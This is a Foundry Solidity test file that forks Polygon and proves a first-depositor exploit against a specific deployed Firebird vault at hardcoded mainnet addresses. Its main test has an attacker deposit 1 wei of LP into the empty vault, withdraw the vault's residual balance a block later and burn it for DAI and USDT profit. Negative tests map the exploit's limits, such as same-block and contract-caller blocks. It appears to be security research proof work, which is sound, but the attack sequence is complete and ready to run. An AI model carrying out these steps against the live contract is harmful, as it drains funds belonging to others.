// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import "forge-std/Test.sol";
import "../src/FirebirdInterfaces.sol";

contract ContractCaller {
    function tryDeposit(address vault, address lp) external {
        IERC20Min(lp).approve(vault, 1);
        IFirebirdVault(vault).deposit(1, 0);
    }
}

contract FirebirdForkProofTest is Test {
    address constant VAULT = 0x1d96B742F93CB0038ECb7Aa9643807CF2657Ce7e;
    address constant CATLP = 0x8432E5C41C5c9Fd2A4c0c7deF017eFB4F89c1327;
    address constant DAI   = 0x8f3Cf7ad23Cd3CaDbD9735AFf958023239c6A063;
    address constant USDT  = 0xc2132D05D31c914a87C6611C10748AEb04B58e8F;
    address constant CONTROLLER = 0x62c1B18902674AbEbB0B354dd4b3A511A73f97f0;
    address constant STRATEGY = 0xb6003FBAC426c331469Fd61Fa1D8E9bb52D8dD19;
    address constant FARM = 0x4ce9Ae2f5983e19AebF5b8Bae4460f2B9EcE811a;
    address constant EOABENIGN = address(0xB0B);

    address attacker = address(0xBEEF);
    uint256 forkBlock;

    function setUp() public {
        string memory rpc = vm.envOr("FORK_RPC_URL", string("https://polygon.drpc.org"));
        if (vm.envExists("FORK_BLOCK")) {
            forkBlock = vm.envUint("FORK_BLOCK");
            vm.createSelectFork(rpc, forkBlock);
        } else {
            vm.createSelectFork(rpc);
            forkBlock = block.number;
        }
        deal(DAI, attacker, 1e18);
        deal(USDT, attacker, 1e6);
        deal(DAI, EOABENIGN, 1e18);
        deal(USDT, EOABENIGN, 1e6);
    }

    function _acquireLpAndDeposit(address who) internal returns (uint256 minted, uint256 shares) {
        vm.startPrank(who, who);
        IERC20Min(DAI).transfer(CATLP, 1e12);
        IERC20Min(USDT).transfer(CATLP, 1000);
        minted = IUniV2Pair(CATLP).mint(who);
        require(minted > 0, "no lp");
        IERC20Min(CATLP).approve(VAULT, 1);
        shares = IFirebirdVault(VAULT).deposit(1, 0);
        vm.stopPrank();
    }

    function test_latest_exploit_capture() public {
        IFirebirdVault vault = IFirebirdVault(VAULT);
        IUniV2Pair pair = IUniV2Pair(CATLP);
        uint256 preBal = vault.balance();
        uint256 preSupply = vault.totalSupply();
        uint256 pairTsBefore = pair.totalSupply();
        require(preSupply == 0, "not empty");
        require(preBal > 0, "no balance");
        require(vault.token() == CATLP, "token");
        require(!vault.depositPaused() && !vault.withdrawPaused(), "paused");
        require(IVaultControllerMin(CONTROLLER).withdrawalFee() == 0, "controller fee");
        require(IVaultMasterMin(vault.getVaultMaster()).withdrawalProtectionFee() == 0, "protection fee");

        uint256 startDai = IERC20Min(DAI).balanceOf(attacker);
        uint256 startUsdt = IERC20Min(USDT).balanceOf(attacker);

        (uint256 minted, uint256 shares) = _acquireLpAndDeposit(attacker);
        require(shares == 1, "shares != 1");
        require(vault.totalSupply() == 1, "supply != 1");

        vm.roll(block.number + 1);
        vm.startPrank(attacker, attacker);
        uint256 out = vault.withdraw(shares, 0);
        uint256 lpBal = IERC20Min(CATLP).balanceOf(attacker);
        IERC20Min(CATLP).transfer(CATLP, lpBal);
        (uint256 dOut, uint256 uOut) = pair.burn(attacker);
        vm.stopPrank();

        uint256 daiProfit = IERC20Min(DAI).balanceOf(attacker) - startDai;
        uint256 usdtProfit = IERC20Min(USDT).balanceOf(attacker) - startUsdt;

        emit log_named_uint("fork block", forkBlock);
        emit log_named_uint("preBalance CAT-LP wei", preBal);
        emit log_named_uint("pair totalSupply before (fee mint pending)", pairTsBefore);
        emit log_named_uint("minted LP wei", minted);
        emit log_named_uint("vault shares", shares);
        emit log_named_uint("withdraw out CAT-LP wei", out);
        emit log_named_uint("DAI out wei", dOut);
        emit log_named_uint("USDT out units", uOut);
        emit log_named_uint("DAI profit wei", daiProfit);
        emit log_named_uint("USDT profit units", usdtProfit);
        require(daiProfit > 0.95e18 && usdtProfit > 950_000, "profit below expected ~$1.9");
        require(vault.totalSupply() == 0, "supply not restored to 0");
        require(vault.balance() == 0, "vault not emptied");
    }

    function test_negative_same_block_withdraw_reverts() public {
        (uint256 minted, uint256 shares) = _acquireLpAndDeposit(attacker);
        require(minted > 0 && shares == 1, "setup");
        vm.prank(attacker, attacker);
        vm.expectRevert(bytes("REENTR MINT-BURN"));
        IFirebirdVault(VAULT).withdraw(shares, 0);
    }

    function test_negative_contract_caller_blocked() public {
        ContractCaller c = new ContractCaller();
        // give the contract LP; call is from a contract (msg.sender != tx.origin and isContract)
        deal(CATLP, address(c), 1);
        vm.expectRevert(bytes("contract not support"));
        vm.prank(tx.origin, tx.origin);
        c.tryDeposit(VAULT, CATLP);
    }

    function test_negative_nonfirst_depositor_gets_zero_shares() public {
        // Benign first depositor takes the vault (proves exploit is first-depositor-only race).
        (uint256 m1, uint256 s1) = _acquireLpAndDeposit(EOABENIGN);
        require(m1 > 0 && s1 == 1, "benign deposit");
        vm.startPrank(attacker, attacker);
        IERC20Min(DAI).transfer(CATLP, 1e12);
        IERC20Min(USDT).transfer(CATLP, 1000);
        IUniV2Pair(CATLP).mint(attacker);
        IERC20Min(CATLP).approve(VAULT, 1);
        uint256 s2 = IFirebirdVault(VAULT).deposit(1, 0);
        vm.stopPrank();
        emit log_named_uint("second depositor shares", s2);
        require(s2 == 0, "second depositor unexpectedly got shares");
        require(IFirebirdVault(VAULT).totalSupply() == 1, "supply changed");
    }
}
